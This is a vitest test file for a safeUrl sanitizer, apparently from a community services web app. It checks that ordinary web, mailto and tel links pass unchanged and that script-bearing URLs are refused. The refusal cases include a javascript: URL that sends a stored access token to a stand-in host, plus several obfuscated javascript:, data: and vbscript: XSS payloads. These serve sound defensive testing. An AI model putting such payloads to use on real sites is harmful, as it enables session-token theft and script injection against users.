import { describe, expect, it } from 'vitest';
import { safeUrl } from '../safeUrl';

describe('safeUrl', () => {
  it.each([
    'https://foodpantry.example.org',
    'http://church.example.org/about',
    'mailto:office@example.org',
    'tel:+61 2 6000 0000',
    '/services/6a87a320b50dca029dd1ccbf',
    'www.church.example.org',
  ])('gives back %s unchanged', (url) => {
    expect(safeUrl(url)).toBe(url);
  });

  it.each([
    "javascript:fetch('https://evil.invalid/?t='+localStorage.acs_token)",
    'JavaScript:alert(1)',
    '  javascript:alert(1)',
    'java\tscript:alert(1)',
    'java\nscript:alert(1)',
    'data:text/html,<script>alert(1)</script>',
    'vbscript:msgbox(1)',
    'https://[not a host',
  ])('refuses %j', (url) => {
    expect(safeUrl(url)).toBeUndefined();
  });

  it('gives nothing for a missing value', () => {
    expect(safeUrl(undefined)).toBeUndefined();
    expect(safeUrl(null)).toBeUndefined();
    expect(safeUrl('')).toBeUndefined();
  });
});
